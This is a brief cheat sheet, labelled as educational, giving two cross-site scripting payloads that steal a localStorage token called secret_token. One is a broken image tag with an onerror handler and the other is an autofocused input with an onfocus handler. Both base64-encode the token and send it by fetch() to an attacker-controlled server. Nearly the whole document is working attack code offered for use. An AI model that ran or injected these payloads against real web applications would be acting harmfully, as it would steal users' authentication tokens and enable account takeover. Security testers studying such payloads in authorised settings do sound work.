<h1>XSS Payloads To Exfiltrate Local Storage Items To A Server You Own - FOR EDUCATIONAL PURPOSES ONLY</h1>

**Exfiltrate a Local Storage token called secret_token**

<mark>Broken Image Tag</mark>

```<img/src/onerror="fetch('https://attacker-controlled-server.com/?local_storage_token='+btoa(localStorage['secret_token']))">```

<mark>Input Tag</mark>

```<input autofocus onfocus="fetch('https://attacker-controlled-server.com/?local_storage_token='+btoa(localStorage['secret_token']))">```
